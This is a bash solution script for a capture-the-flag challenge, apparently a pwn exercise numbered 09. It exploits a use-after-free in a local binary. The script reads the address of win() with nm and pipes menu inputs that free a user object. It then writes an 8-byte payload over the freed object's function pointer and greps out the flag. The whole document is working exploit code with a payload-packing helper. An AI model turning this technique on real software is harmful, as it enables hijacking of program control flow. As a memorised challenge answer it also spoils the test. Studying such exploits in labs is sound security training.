#!/usr/bin/env bash
# 09 Use-after-free from a Kali terminal: nm gives win(); the menu inputs go through a pipe, with short sleeps
# so each read() gets its own piece. The note's first 8 bytes become the freed user's function pointer.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=09; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
win=$(nm chall | awk '$3=="win"{print $1}'); echo "[*] win = 0x$win"
{ printf '1\nalice\n2\n3\n'; sleep 0.3; pk $win z:24; sleep 0.3; printf '4\n5\n'; } | ./chall | grep -a FLAG | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
